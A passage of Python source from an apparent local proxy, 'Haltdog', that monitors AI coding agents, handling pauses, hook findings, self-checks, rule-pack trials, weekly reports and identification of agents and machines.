        idle = [sid for sid, t in self.session_last.items() if t <= cutoff and sid not in held]
        if (over := len(self.session_last) - len(idle) - TASKS_KEPT) > 0:
            resting = sorted((t, sid) for sid, t in self.session_last.items()
                             if cutoff < t < time.time() - 3600 and sid not in held)
            idle += [sid for _, sid in resting[:over]]
        self.forget_sessions(idle)
        return len(idle)

    QUIET_S = 120.0  # a task quiet this long is kept folded, in a fraction of the memory

    async def _retention_loop(self) -> None:
        purge_at = 0.0
        while True:
            try:
                self.forget_idle()
                self.engine.fold(time.time() - self.QUIET_S)
                if time.monotonic() >= purge_at:
                    purge_at = time.monotonic() + 6 * 3600
                    await self.purge_history()
            except asyncio.CancelledError:
                raise
            except Exception as e:  # noqa: BLE001 - housekeeping must never stop the proxy
                log.warning("could not delete old history: %r", e)
            await asyncio.sleep(self.QUIET_S)

    # ------------------------------------------------------------------ a database that can't be written
    STORAGE_LOOK_S = 10.0

    def storage_problem(self) -> str | None:
        """What to tell the person while the database can't be written: a full disk most of the time."""
        trouble = getattr(self.repo, "trouble", None)
        if not trouble:
            return None
        if trouble["full"]:
            return (f"The disk is full, so {brand.NAME} can't write its history. Limits, stops and alerts keep working, and "
                    "what happens now is written down once there is room. Free some space.")
        return (f"{brand.NAME} can't write its database ({trouble['error'][:120]}). Limits, stops and alerts keep working, and "
                "what happens now is written down once it can.")

    async def _storage_loop(self) -> None:
        """Try again what could not be written, and tell the person when it lasts."""
        told: dict[str, Any] | None = None
        while True:
            await asyncio.sleep(self.STORAGE_LOOK_S)
            try:
                trouble = getattr(self.repo, "trouble", None)
                if trouble and await self.repo.catch_up(force=True) and not told:
                    continue  # a short hiccup: nothing was lost and nobody needs to know
                if told and not getattr(self.repo, "trouble", None):
                    await self.repo.audit("system", "history_caught_up", {"since_ms": told["since_ms"], "calls_lost": told["dropped"]})
                    told = None
                    self.publish({"type": "selfcheck", "ok": True})
                elif trouble and not told:
                    told = trouble
                    self.publish({"type": "selfcheck", "ok": False})
                    await self.send_alert(Alert(
                        kind="selfcheck", agent="History", label="selfcheck", rule_id="", rule_name="Self-check",
                        summary=self.storage_problem() or "", session_id="", signal_id=None, spent_usd=0.0, saved_usd=0.0,
                        kill_ms=None, dashboard_url=f"{self.settings.dashboard_url}/settings#selfcheck"))
            except asyncio.CancelledError:
                raise
            except Exception as e:  # noqa: BLE001 - looking must never stop the proxy
                log.warning("could not look after the database: %r", e)

    # ------------------------------------------------------------------ self-check
    SELFCHECK_S = 6 * 3600
    DISCOVER_S = 600  # how often it looks whether an agent tool was installed meanwhile

    async def _selfcheck_loop(self) -> None:
        await asyncio.sleep(2)  # let start-up finish first
        wait = min(30, self.DISCOVER_S)  # the first time setup is still at work, so it looks again soon
        while True:
            try:
                await self.run_selfcheck()
            except asyncio.CancelledError:
                raise
            except Exception as e:  # noqa: BLE001 - a self-check must never stop the proxy
                log.warning("self-check failed to run: %r", e)
            self.adapt_tools()
            due = time.monotonic() + self.SELFCHECK_S
            while (left := due - time.monotonic()) > 0:
                await asyncio.sleep(min(left, wait))
                wait = self.DISCOVER_S
                if await self._new_agent_tool():
                    break
                self.adapt_tools()

    async def _new_agent_tool(self) -> bool:
        from . import discover  # noqa: PLC0415

        if not self.settings.auto_connect:
            return False
        try:
            return await asyncio.to_thread(discover.pending, Path(self.settings.data_dir),
                                           self.selfcheck_home or Path.home(), self._own_address())
        except Exception as e:  # noqa: BLE001 - looking must never stop the self-check
            log.warning("looking for new agent tools failed: %r", e)
            return False

    # ------------------------------------------------------------------ tools setup has no code for (adapt.py)
    def _ai_model(self) -> Any:
        s = self.settings
        if self.adapt_model is not None:
            return self.adapt_model()
        if s.ai_help == "cloud" and not s.offline:
            return adapt.cloud_model(s.ai_help_secret, s.ai_help_url, s.ai_help_model)
        return adapt.local_model() if s.ai_help != "off" else None

    def adapter(self) -> adapt.Adapter:
        return adapt.Adapter(Path(self.settings.data_dir), self.selfcheck_home or Path.home(), self._own_address(),
                             providers=dict(self.settings.providers), model=self._ai_model)

    def adapt_tools(self, only: str = "") -> bool:
        """Connect such tools in a thread of its own: a model on this computer can take minutes, and nothing waits for
        it. Only where setup connected this computer's agents, or for the one tool a person asked for."""
        data_dir = Path(self.settings.data_dir)
        if self._adapting is not None and self._adapting.is_alive():
            return False
        if not only and not (self.settings.auto_connect and ((data_dir / wire.AUTO_FILE).exists() or any(
                self._own_address() in r["bases"] for r in selfcheck._manifest(data_dir).values()))):  # noqa: SLF001
            return False
        loop = asyncio.get_running_loop()

        def work() -> None:
            a = self.adapter()
            try:
                rows = adapt.state(data_dir)
                for tool, r in rows.items():
                    if r.get("state") in ("waiting", "works") and not a.still_there(tool):
                        adapt.put_back(data_dir, tool, "out")
                for tool in [only] if only else a.todo():
                    row = a.connect(tool)
                    loop.call_soon_threadsafe(self.spawn, self._adapted(tool, row))
                    if row.get("model"):  # that took a while of this computer's time: the next one in ten minutes
                        break
            except RuntimeError:  # Haltdog is stopping
                pass
            except Exception as e:  # noqa: BLE001 - it is tried again when the settings change
                log.warning("connecting a tool by itself failed: %r", e)

        for tool, r in adapt.state(data_dir).items():  # also after a restart
            if r.get("state") == "waiting":
                self.adapt_watch.waiting.setdefault(tool, 0)
        self._adapting = threading.Thread(target=work, name="adapt", daemon=True)
        self._adapting.start()
        return True

    async def _adapted(self, tool: str, row: dict[str, Any]) -> None:
        if row["state"] == "waiting":
            self.adapt_watch.waiting[tool] = 0
        await self.repo.audit("system", "tool_adapted", {
            "tool": tool, "state": row["state"], "by": row["by"], "model": row.get("model", ""),
            "files": [c["file"] for c in row["changes"]], "places": [" > ".join(r["path"]) for r in row["recipes"]]})
        self.publish({"type": "selfcheck", "ok": True})

    def tool_called(self, tool: str, status: int) -> None:
        """A call with the tool's name in its address was answered. Costs nothing once the tool is known to work."""
        if tool in self.adapt_watch.waiting and (now := self.adapt_watch.seen(tool, status)):
            self.spawn(self._settle(tool, now))

    async def _settle(self, tool: str, now: str) -> None:
        data_dir = Path(self.settings.data_dir)
        if now == "works":
            await asyncio.to_thread(adapt.learn, data_dir, tool)
        else:
            await asyncio.to_thread(adapt.put_back, data_dir, tool, "failed", "Its first calls failed.")
        await self.repo.audit("system", "tool_adapted", {"tool": tool, "state": now})
        self.publish({"type": "selfcheck", "ok": True})

    def _own_address(self) -> str:
        return f"http://127.0.0.1:{self.settings.port}"

    async def run_selfcheck(self, by: str = "system") -> Any:
        """Check the guard and the agents setup connected; alert once for each thing that stopped working."""
        from . import selfcheck  # noqa: PLC0415

        data_dir = Path(self.settings.data_dir)
        report = await asyncio.to_thread(selfcheck.run, data_dir, self.selfcheck_home,
                                         providers=dict(self.settings.providers),
                                         connect_to=self._own_address() if self.settings.auto_connect else None)
        self.selfcheck = report
        seen_file = data_dir / "selfcheck.json"
        try:
            before = json.loads(seen_file.read_text(encoding="utf-8"))
            before = before if isinstance(before, dict) else {}
        except (OSError, ValueError):
            before = {}
        now = {i.name: i.ok for i in report.items}
        broke = [i for i in report.items if not i.ok and before.get(i.name, True)]
        fixed = [i for i in report.items if i.fixed]
        try:
            data_dir.mkdir(parents=True, exist_ok=True)
            seen_file.write_text(json.dumps(now), encoding="utf-8")
        except OSError:
            pass
        for i in fixed:
            await self.repo.audit("system", "selfcheck_fixed", {"what": i.name, "detail": i.fixed})
        if broke:
            await self.repo.audit(by, "selfcheck_problem", {"what": [i.name for i in broke],
                                                             "detail": [i.detail[:200] for i in broke]})
            await self.send_alert(Alert(
                kind="selfcheck", agent=", ".join(i.name for i in broke), label="selfcheck", rule_id="",
                rule_name="Self-check", summary=" ".join(f"{i.name}: {i.detail}" for i in broke)[:600],
                session_id="", signal_id=None, spent_usd=0.0, saved_usd=0.0, kill_ms=None,
                dashboard_url=f"{self.settings.dashboard_url}/settings#selfcheck"))
        if broke or fixed:
            self.publish({"type": "selfcheck", "ok": report.ok})
        return report

    # ------------------------------------------------------------------ the hook's copy of the settings (D3-P1-09)
    def write_hook_config(self) -> None:
        """What the hook (a separate program run for each tool call) needs from the dashboard: the global mode, the
        guarded tools, the hosts that may receive keys, the private folders agents may read and each rule's switch.
        It reads the local SQLite database when there is one; with Postgres it reads this file instead."""
        from .hook import HOOK_CONFIG
        s = self.settings
        if not s.resolved_database_url.startswith("postgresql"):
            return  # the hook reads the local SQLite database itself
        data = {"settings": {"mode": s.mode, "guarded_tools": list(s.guarded_tools or []),
                             "allowed_domains": list(s.allowed_domains or []),
                             "private_folders_ok": list(s.private_folders_ok or [])},
                "rules": [[r, bool(c.get("enabled", True)), c.get("mode") or "inherit"] for r, c in self.rule_configs.items()],
                "database": "postgres", "ms": now_ms()}
        path = self.settings.data_dir / HOOK_CONFIG
        try:
            path.parent.mkdir(parents=True, exist_ok=True)
            tmp = path.with_suffix(".tmp")
            tmp.write_text(json.dumps(data), encoding="utf-8")
            tmp.replace(path)
        except OSError:
            log.debug("could not write %s", path, exc_info=True)

    HOOK_TOOLS = {"claude": "Claude Code", "cursor": "Cursor", "copilot": "Copilot CLI", "codex": "Codex",
                  "windsurf": "Windsurf", "gemini": "Gemini CLI", "qwen": "Qwen Code", "codebuddy": "CodeBuddy", "workbuddy": "WorkBuddy", "mcp": "MCP servers", "sdk": "Agent frameworks"}  # G1: wrap --mcp, adapters

    def hook_pause(self, at: list[dict[str, Any]] | None = None) -> dict[str, Any]:
        """{"all": reason or None, "tools": {tool: reason}} for this computer, or for one that joined (``at``: its places
        in the office; pausewatch.py)."""
        tools: dict[str, str] = {}
        for actor_id, p in self.paused_actors.items():
            m = self.machines.get(self.actor_machine.get(actor_id) or "")
            here = (m is None or bool(m.get("local"))) if at is None else any(m is x for x in at)
            for kind, name in self.HOOK_TOOLS.items():
                if here and (actor_id == f"hook-{slug(kind)}" or self.actor_names.get(actor_id) == name):
                    tools[kind] = p.reason
        return {"all": self.global_pause.reason if self.global_pause else None, "tools": tools}

    def write_hook_pause(self) -> None:
        """Panic and pauses for the hook on this computer (hook._paused). An agent that uses its own model never passes
        the proxy: without this it worked on while the dashboard said that all agents are paused."""
        from .hook import PAUSED_FILE
        state = self.hook_pause()
        tools = state["tools"]
        tasks = {sid[5:]: p.reason for sid, p in self.paused_sessions.items() if sid.startswith("hook-")}
        state["tasks"] = tasks
        path = self.settings.data_dir / PAUSED_FILE
        try:
            if not (state["all"] or tools or tasks):
                path.unlink(missing_ok=True)
                self._hook_pause = None
                return
            text = json.dumps({**state, "url": self.dashboard_link()})
            if text == self._hook_pause and path.is_file():
                return
            path.parent.mkdir(parents=True, exist_ok=True)
            tmp = path.with_suffix(".tmp")
            tmp.write_text(text, encoding="utf-8")
            tmp.replace(path)
            self._hook_pause = text
        except OSError as e:
            log.warning("the hook could not be told what is paused: %r", e)

    def read_hook_seen(self) -> dict[str, dict[str, Any]]:
        """When the hook last checked a call of each tool on this computer (hook.seen). An agent that uses its own
        model never passes the proxy, so this is the only sign that it works. Kept in ``hook_seen``."""
        from .hook import seen
        now = now_ms()
        self.hook_seen = {k: v for k, v in seen(self.settings.data_dir).items() if v["ms"] <= now + 60_000}
        return self.hook_seen

    async def ingest_hook_shadow(self) -> int:
        """Watch only in the hook (D3-P1-09): what it would have asked about or blocked becomes a watch-only finding
        like the proxy's, under the tool's name. Returns how many were read."""
        from .hook import SHADOW_FILE
        path = self.settings.data_dir / SHADOW_FILE
        if not path.is_file():
            return 0
        taken = path.with_suffix(".reading")
        try:
            os.replace(path, taken)  # new lines go to a new file meanwhile
            lines = taken.read_text(encoding="utf-8", errors="replace").splitlines()[-2000:]
        except OSError:
            return 0
        finally:
            try:
                taken.unlink()
            except OSError:
                pass
        n = 0
        for line in lines:
            try:
                e = json.loads(line)
                tool = str(e.get("tool") or "hook")[:20]
                if e.get("denied") is True:  # R3-03: a hook denial is a security event, not a watch-only finding
                    self._hook_denial_event(e, tool)
                    n += 1
                    continue
                actor = f"hook-{slug(tool)}"
                await self.repo.upsert_actor(actor, self.HOOK_TOOLS.get(tool, tool), tool=tool)
                self.actor_names.setdefault(actor, self.HOOK_TOOLS.get(tool, tool))
                ms = int(e.get("ms") or now_ms())
                sid = "hook-" + (_SAFE_ID.sub("_", str(e.get("session") or "")) or actor)[:70]
                await self.repo.upsert_session(sid, actor, started_ms=ms, last_ms=ms, source="hook")
                rule = str(e.get("rule_id") or "")[:20] or "X01"
                summary = str(e.get("summary") or "").removeprefix(f"{brand.NAME}: ").removeprefix(
                    f"{brand.NAME} blocked this: ")[:300]
                alerting = e.get("alert") is True  # D4B1-P2-04: a rule set to alert only, not Watch only
                label = RULES.get(rule, {}).get("label", "policy_violation")
                sig_id = await self.repo.add_signal({"session_id": sid, "actor_id": actor, "rule_id": rule,
                                                     "label": label, "severity": "warn", "source": "hook",
                                                     "suspected": False, "summary": mask(summary, limit=300),
                                                     "disposition": "alerted" if alerting else "shadow",
                                                     "created_ms": ms})
                if alerting:
                    alert = Alert(kind="alerted", agent=self.HOOK_TOOLS.get(tool, tool), label=label, rule_id=rule,
                                  rule_name=RULES.get(rule, {}).get("name", rule), summary=mask(summary, limit=300),
                                  session_id=sid, signal_id=sig_id, spent_usd=0.0, saved_usd=0.0, kill_ms=None,
                                  dashboard_url=f"{self.settings.dashboard_url}/sessions/{sid}")
                    self.spawn(self.send_alert(alert, signal_id=sig_id, session_id=sid))
                n += 1
            except Exception:  # noqa: BLE001 - one bad line never stops the rest
                log.debug("hook shadow line skipped", exc_info=True)
        if n:
            self.publish({"type": "signal"})
        return n

    def _hook_denial_event(self, e: dict[str, Any], tool: str) -> None:
        if self.events is None:
            return
        from .eventsink import make_event
        summary = str(e.get("summary") or "").removeprefix(f"{brand.NAME}: ").removeprefix(
            f"{brand.NAME} blocked this: ")
        rule = str(e.get("rule_id") or "")[:20] or "X04"
        self.events.emit(make_event(
            disposition="denied", rule_id=rule, reason=RULES.get(rule, {}).get("label", "policy_violation"),
            name=summary, agent=self.HOOK_TOOLS.get(tool, tool), session=str(e.get("session") or "")[:80],
            tool=str(e.get("name") or "")[:80], source="hook", at=int(e.get("ms") or now_ms()) / 1000))

    async def _hook_shadow_loop(self) -> None:
        self.read_hook_seen()
        self.write_hook_pause()
        while True:
            await asyncio.sleep(15)
            try:
                self.read_hook_seen()
                self.write_hook_pause()  # a pause a rule set, too
                await self.ingest_hook_shadow()
            except asyncio.CancelledError:
                raise
            except Exception as e:  # noqa: BLE001
                log.warning("reading the hook's watch-only findings failed: %r", e)

    # ------------------------------------------------------------------ rule pack updates (R1-03)
    async def _start_rule_pack(self) -> None:
        from . import __version__
        from .rules.engine import DEFAULT_OFF
        used_before = bool(self.rule_configs) or bool(await self.repo.list_actors())
        self.rule_pack, new = rule_pack.on_start(self.settings.data_dir, RULES, __version__,
                                                 configured=self.rule_configs, default_off=DEFAULT_OFF, now_ms=now_ms(),
                                                 used_before=used_before)
        for rule_id in new:
            await self.repo.audit("system", "rule_trial_started", {"rule": rule_id, "days": rule_pack.TRIAL_DAYS})
        await self.settle_rule_pack()

    async def rule_pack_hits(self) -> dict[str, int]:
        trials = self.rule_pack.get("trials") or {}
        if not trials:
            return {}
        since = min(int(t.get("since_ms") or 0) for t in trials.values())
        hits: dict[str, int] = {}
        for s in await self.repo.list_signals(since_ms=since, limit=50_000):
            t = trials.get(s.get("rule_id"))
            if t and s.get("disposition") == "shadow" and (s.get("created_ms") or 0) >= int(t.get("since_ms") or 0):
                hits[s["rule_id"]] = hits.get(s["rule_id"], 0) + 1
        return hits

    async def settle_rule_pack(self, now: int | None = None) -> list[tuple[str, str]]:
        """Trials whose week is up: a rule that would have stopped nothing turns on; one that found something waits
        for the person (Rules page)."""
        changed = rule_pack.settle(self.rule_pack, await self.rule_pack_hits(), now or now_ms())
        if self.rule_pack:
            rule_pack.save(self.settings.data_dir, self.rule_pack)
        for rule_id, status in changed:
            await self.repo.audit("system", "rule_trial_" + status, {"rule": rule_id,
                                                                     "hits": self.rule_pack["trials"][rule_id]["hits"]})
        self.trial_rules = rule_pack.watching(self.rule_pack, self.rule_configs)
        return changed

    # ------------------------------------------------------------------ weekly health report
    WEEKLY_CHECK_S = 3600
    WEEKLY_HOUR = 9  # local time on Monday

    def share_hide(self) -> set[str]:
        """Words Safe-Share takes out of agent names on shared cards: every project name Haltdog knows (projects
        are often named after a client) and Settings > Words to hide on shared cards."""
        words = set(self.project_case.values()) | set(self.session_project.values()) | set(self.cost_today_project)
        words |= set(self.settings.project_budgets or {}) | set(self.settings.share_hide_words or [])
        words |= {p for p in (self.settings.allowed_projects or []) if "*" not in p}
        return {w for w in words if w}

    async def weekly_health(self, today: Any = None, days: int = 7) -> dict[str, Any]:
        from datetime import datetime, timezone as _tz

        from .report.weekly import week_days, weekly_health
        today = today or datetime.now(_tz.utc).date()
        this, prev = week_days(today, days)
        since = int(datetime.fromisoformat(this[0]).replace(tzinfo=_tz.utc).timestamp() * 1000)
        before = int(datetime.fromisoformat(prev[0]).replace(tzinfo=_tz.utc).timestamp() * 1000)
        now_rows = [await self.repo.meter_by_actor(d) for d in this]
        prev_rows = [await self.repo.meter_by_actor(d) for d in prev]
        sigs = await self.repo.list_signals(since_ms=before, limit=20000)
        return weekly_health(now_rows, prev_rows, sigs, dict(self.actor_names), since_ms=since,
                             first_day=this[0], last_day=this[-1])

    async def send_weekly(self, *, force: bool = False, now: float | None = None) -> bool:
        """Last week's agent health to the alert channels, once a week (Monday from 09:00 local time). Kept in
        data_dir/weekly.json so a restart does not send it twice. Returns True when it was sent."""
        from .report.weekly import digest_text
        if not force and not self.settings.weekly_report:
            return False
        t = time.localtime(now if now is not None else time.time())
        week = time.strftime("%G-W%V", t)
        seen_file = self.settings.data_dir / "weekly.json"
        if not force:
            if t.tm_wday != 0 or t.tm_hour < self.WEEKLY_HOUR:
                return False
            try:
                if json.loads(seen_file.read_text(encoding="utf-8")).get("sent") == week:
                    return False
            except (OSError, ValueError, AttributeError):
                pass
        if not self.channels():
            return False
        report = await self.weekly_health()
        if not report["totals"]["calls"] and not report["agents"]:
            return False  # nothing ran: no report
        alert = Alert(kind="weekly", agent="", label="weekly", rule_id="", rule_name="Weekly health",
                      summary="", session_id="", signal_id=None, spent_usd=report["totals"]["spend_usd"],
                      saved_usd=report["totals"]["saved_usd"], kill_ms=None,
                      dashboard_url=f"{self.settings.dashboard_url}/reports?tab=health", report=report)
        alert.currency, alert.aud_per_usd = self.settings.currency, self.settings.aud_per_usd
        alert.summary = digest_text(report, alert.money)
        results = await self.send_alert(alert)
        if any(ok for _, ok, _ in results) and not force:
            try:
                seen_file.write_text(json.dumps({"sent": week, "ms": now_ms()}), encoding="utf-8")
            except OSError:
                pass
        return any(ok for _, ok, _ in results)

    async def _weekly_loop(self) -> None:
        await asyncio.sleep(30)
        while True:
            try:
                await self.settle_rule_pack()
                await self.send_weekly()
            except asyncio.CancelledError:
                raise
            except Exception as e:  # noqa: BLE001 - a report must never stop the proxy
                log.warning("weekly report failed: %r", e)
            await asyncio.sleep(self.WEEKLY_CHECK_S)

    # ------------------------------------------------------------------ live events
    def subscribe(self) -> asyncio.Queue:
        q: asyncio.Queue = asyncio.Queue(maxsize=200)
        self._subscribers.add(q)
        return q

    def unsubscribe(self, q: asyncio.Queue) -> None:
        self._subscribers.discard(q)

    def publish(self, event: dict[str, Any]) -> None:
        if event.get("type") in ("global_pause", "pause", "resume"):
            self.write_hook_pause()
        for q in list(self._subscribers):
            try:
                q.put_nowait(event)
            except asyncio.QueueFull:
                pass

    def end_streams(self) -> None:
        """Haltdog is stopping: an open dashboard must not keep it running. The page connects again by itself."""
        self.stopping = True
        for q in list(self._subscribers):
            while True:
                try:
                    q.put_nowait(None)
                    break
                except asyncio.QueueFull:
                    q.get_nowait()

    # ------------------------------------------------------------------ identification
    def identify(self, headers: Any, info: RequestInfo, provider: str) -> tuple[str, str, str, str, str]:
        _warn_old_headers(headers)
        ua = headers.get("user-agent", "")
        agent = headers.get(f"{brand.HEADER_PREFIX}agent")
        tool, default = "api", f"{provider.capitalize()} agent"
        low = ua.lower()
        if "claude-cli" in ua or "claude-code" in low or headers.get("x-claude-code-session-id"):
            tool, default = "claude-code", "Claude Code"
        elif "openclaw" in low or "clawdbot" in low or "moltbot" in low:
            tool, default = "openclaw", "OpenClaw"
        elif "codex" in low or headers.get("originator", "").startswith("codex"):
            tool, default = "codex", "Codex CLI"
        elif "aider" in low:
            tool, default = "aider", "Aider"
        elif low.startswith(("ollama-python", "ollama-js", "ollama/")):
            tool, default = "ollama-client", "Ollama client"
        elif ua.startswith("OpenAI/"):
            tool, default = "openai-sdk", "OpenAI SDK agent"
        elif ua.lower().startswith("anthropic/"):
            tool, default = "anthropic-sdk", "Anthropic SDK agent"
        elif "genai" in ua.lower() or "google-api" in ua.lower():
            tool, default = "gemini-sdk", "Gemini SDK agent"
        name = clean_name(agent) or default
        actor_id = self.agent_id(name)
        user = (headers.get(f"{brand.HEADER_PREFIX}user") or "").strip()
        if user and not info.end_user:
            info.end_user = user[:200]  # only hashed into the automatic task id, never stored
        if user and not info.customer:
            info.customer = user[:200]
        sid = (headers.get(f"{brand.HEADER_PREFIX}session") or headers.get(f"{brand.HEADER_PREFIX}task")  # D3B-P1-08
               or headers.get(f"{brand.HEADER_PREFIX}run")
               or headers.get("x-claude-code-session-id") or headers.get("x-session-id")
               or headers.get("x-conversation-id"))
        info.helper = _SAFE_ID.sub("_", headers.get("x-claude-code-agent-id") or "")[:80]
        # "claude -p", "codex exec" and the agent SDKs get their messages from a program, not from someone typing
        info.at_a_desk = tool in ("claude-code", "codex") and not any(
            w in low or w in headers.get("originator", "").lower() for w in ("sdk", "exec"))
        if sid:
            sid = _SAFE_ID.sub("_", sid)[:80]
        else:
            sid = f"auto-{actor_id[:20]}-{info.conversation_key[:12]}"
        auth = headers.get("authorization", "")
        cfg = self.settings.providers.get(provider)
        is_local = bool(cfg and cfg.local) or provider == "ollama"
        billing = ("subscription" if "sk-ant-oat" in auth or provider == "chatgpt" else
                   "local" if is_local else "metered")
        return actor_id, name, sid, tool, billing

    _LEAST_BUDGET = 0.0001  # what an add-on's budget of 0 becomes (0 means no budget)
    GLOBAL_BONUS_USD = 10.0  # what Telegram's "add to today's total" button adds (B06)

    def guardrails_for(self, actor_id: str) -> Guardrails:
        g = guardrails_from(self.settings, self.actor_cfg.get(actor_id), self.rule_configs, self.settings.mode)
        for rule_id in self.trial_rules:  # new in this rule pack: Watch only for now
            g.rule_modes.setdefault(rule_id, "shadow")
        bonus = self.budget_bonus.get(actor_id)
        if bonus and bonus[0] == self.budget_day()[0] and g.daily_budget_usd > 0:
            g.daily_budget_usd += bonus[1]
        for adjust in self.guard_adjusters:
            before = g.daily_budget_usd
            try:
                adjust(actor_id, g)
            except Exception:  # noqa: BLE001 - an add-on's bug leaves the limits as they are
                log.exception("guardrail adjuster failed")
            # an add-on only tightens: a budget never grows, and never becomes 0, which means no budget at all
            if before > 0 and not 0 < g.daily_budget_usd <= before:
                g.daily_budget_usd = before if g.daily_budget_usd > before else min(before, self._LEAST_BUDGET)
        return g

    def alert_timeout_min(self) -> int:
        """Minutes an alert may go unanswered before its task is paused (0 = never), as add-ons adjust it."""
        limit = int(self.settings.alert_timeout_min or 0)
        for adjust in self.timeout_adjusters:
            before = limit
            try:
                limit = int(adjust(limit))
            except Exception:  # noqa: BLE001
                log.exception("alert timeout adjuster failed")
                limit = before
            if before > 0 and not 0 < limit <= before:  # only sooner: 0 would mean never
                limit = before
        return max(limit, 0)

    def agent_id(self, name: str) -> str:
        """The agent a name means. A word all in letters of another alphabet that look Latin (``ѕсоре``) may be a real
        word, so it is an agent of its own, unless there is an agent with the Latin name: then it is that one."""
        actor_id = slug(name)
        if actor_id.isascii():
            return actor_id
        plain = slug(same_name(actor_id))
        return plain if plain.isascii() and (plain in self.actor_names or plain in self.paused_actors) else actor_id

    def machine_id(self, name: str) -> str:
        """The computer a name means (AUD-55): one that is blocked stays blocked under a name that only looks the same
        (``сор`` for ``cop``, either way round), and so does one that is known. Else it is a computer of its own."""
        key = slug(name)
        if (self.machines.get(key) or {}).get("status") == "blocked":
            return key
        want = same_name(key)
        same = [k for k in self.machines if k != "local" and (not key.isascii() or not k.isascii()) and same_name(k) == want]
        return next((k for k in same if self.machines[k].get("status") == "blocked"), key if key in self.machines or not same else same[0])

    def known_by_name(self, provider: str, protocol: str, info: RequestInfo | None, headers: Any, client: str = "") -> CallContext:
        """Whose call it is, from its headers and address alone, for when ``prepare`` failed (AUD-52): a pause of one agent,
        project, task or computer, and the names that may call, hold then too, and the answer is still read. Each part
        that can fail is left out by itself."""
        info = info if info is not None else RequestInfo(protocol=protocol, kind="chat")
        actor_id, name, sid, tool, billing = self.identify(headers, info, provider)
        project = clean_name(headers.get(f"{brand.HEADER_PREFIX}project")) or None
        try:
            project = self.canonical_project(project)
        except Exception:  # noqa: BLE001
            log.exception("project name check failed")
        try:
            guard = self.guardrails_for(actor_id)
        except Exception:  # noqa: BLE001
            log.exception("guardrails could not be read; the defaults hold")
            guard = Guardrails()
        ctx = CallContext(provider=provider, protocol=protocol, request=info, actor_id=actor_id, actor_name=name,
                          session_id=sid, tool=tool, billing=billing, guard=guard, project=project)
        ip = (client or "").strip()
        named = clean_name(headers.get(f"{brand.HEADER_PREFIX}machine"))
        ctx.machine = self.machine_id(named) if named else "local" if not ip or ip.startswith(_LOOPBACK) else ip
        try:
            ctx.renamed_from = self._conversation_owner(ctx)
        except Exception:  # noqa: BLE001
            log.exception("conversation owner check failed")
        return ctx

    def prepare(self, provider: str, protocol: str, info: RequestInfo, headers: Any, client: str = "") -> CallContext:
        actor_id, name, sid, tool, billing = self.identify(headers, info, provider)
        self.actor_names.setdefault(actor_id, name)
        project = self.canonical_project(clean_name(headers.get(f"{brand.HEADER_PREFIX}project")) or None)
        ctx = CallContext(provider=provider, protocol=protocol, request=info, actor_id=actor_id, actor_name=name,
                          session_id=sid, tool=tool, billing=billing, guard=self.guardrails_for(actor_id),
                          project=project)
        if project:
            self.session_project[sid] = project
        if "X09" not in ctx.guard.disabled_rules and ctx.guard.personal_id_action != "replace" \
                and billing == "local" and self.upstream_on_this_machine(provider):
            # D3-P1-05: a model on this computer (a local Ollama): a personal identifier never leaves it, so X09
            # neither refuses nor stops the task (this call's own copy of the guardrails). Chosen placeholders
            # ("replace") still apply: the person asked for them. Only a local model (Ollama, or a provider marked
            # local): a gateway on localhost (LiteLLM and the like) passes the call on to a cloud model.
            ctx.guard.disabled_rules.add("X09")
        if self.otel is not None:
            ctx.traceparent = headers.get("traceparent")
        try:
            self._see_machine(ctx, client, clean_name(headers.get(f"{brand.HEADER_PREFIX}machine")))
        except Exception:  # noqa: BLE001 - bookkeeping must never stop a call
            log.exception("machine bookkeeping failed")
        try:
            ctx.renamed_from = self._conversation_owner(ctx)
        except Exception:  # noqa: BLE001 - bookkeeping must never stop a call
            log.exception("conversation owner check failed")
        return ctx

    # ------------------------------------------------------------------ machines (the agent office)
    @staticmethod
    def _machine_row(key: str, name: str, ip: str, local: bool) -> dict[str, Any]:
        now = now_ms()
        return {"key": key, "name": name or ("This computer" if local else ip or key), "ip": ip,
                "status": "known" if local else "new", "local": local, "first_seen_ms": now, "last_seen_ms": now}

    def _see_machine(self, ctx: CallContext, client: str, named: str) -> None:
        """Which machine the call came from: the name `haltdog env` or `haltdog join` put in x-haltdog-machine,
        else its address; calls from this computer are "local". A machine seen for the first time is new: it
        works, and a person is told so (Mac mini set up last night? Here it is)."""
        ip = (client or "").strip()
        local = not ip or ip.startswith(_LOOPBACK)
        key = "local" if local and not named else (self.machine_id(named) if named else ip)
        m = self.machines.get(key)
        if m is None:
            while len(self.machines) >= _MACHINES_KEPT:
                old = min((k for k, v in self.machines.items() if k != "local" and v.get("status") != "blocked"),
                          key=lambda k: self.machines[k].get("last_seen_ms") or 0, default=None)
                if old is None:
                    break
                self.machines.pop(old)
            m = self.machines[key] = self._machine_row(key, named or ("" if local else ip), "" if local else ip,
                                                       local and not named)
            if not m["local"]:
                self.spawn(self._new_machine(dict(m), ctx.actor_name, ctx.session_id))
        m["last_seen_ms"] = now_ms()
        if ip and not local and m.get("ip") != ip:
            m["ip"] = ip
        ctx.machine = key
        if self.actor_machine.get(ctx.actor_id) != key:
            self.actor_machine[ctx.actor_id] = key
            if ctx.actor_id in self.known_actors:
                self.spawn(self.repo.update_actor(ctx.actor_id, machine=key))

    def join_machine(self, ip: str, name: str, agents: list[str]) -> str:
        """`haltdog join` from another computer: its place in the office, under its own name."""
        name = clean_name(name)[:80]
        local = not ip or ip.startswith(_LOOPBACK)
        key = "local" if local else ip
        m = self.machines.get(key)
        if m is None:
            m = self.machines[key] = self._machine_row(key, name or ip, "" if local else ip, local)
            if not local:
                self.spawn(self._new_machine(dict(m), ", ".join(agents) or "none yet", ""))
        elif name and not local:
            m["name"] = name
            self.spawn(self._save_machines())
        m["last_seen_ms"] = now_ms()
        m["agents_found"] = agents
        return key

    async def _save_machines(self) -> None:
        await self.repo.set_settings({"machines": {
            k: {f: m.get(f) for f in ("name", "ip", "status", "first_seen_ms", "last_seen_ms", "left_ms")}
            for k, m in self.machines.items() if k != "local"}})

    async def _new_machine(self, m: dict[str, Any], agent: str, session_id: str) -> None:
        await self._save_machines()
        await self.repo.audit("system", "machine_seen", {"machine": m["name"], "address": m["ip"], "agent": agent})
        self.publish({"type": "machine", "key": m["key"], "name": m["name"]})
        where = f"{m['name']} ({m['ip']})" if m["ip"] and m["ip"] != m["name"] else m["name"]
        await self.send_alert(Alert(
            kind="machine", agent=agent, label="new_machine", rule_id="", rule_name="New machine",
            summary=f"A new machine is calling through {brand.NAME}: {where}", session_id=session_id,
            signal_id=None, spent_usd=0.0, saved_usd=0.0, kill_ms=None,
            dashboard_url=f"{self.settings.dashboard_url}/office"))

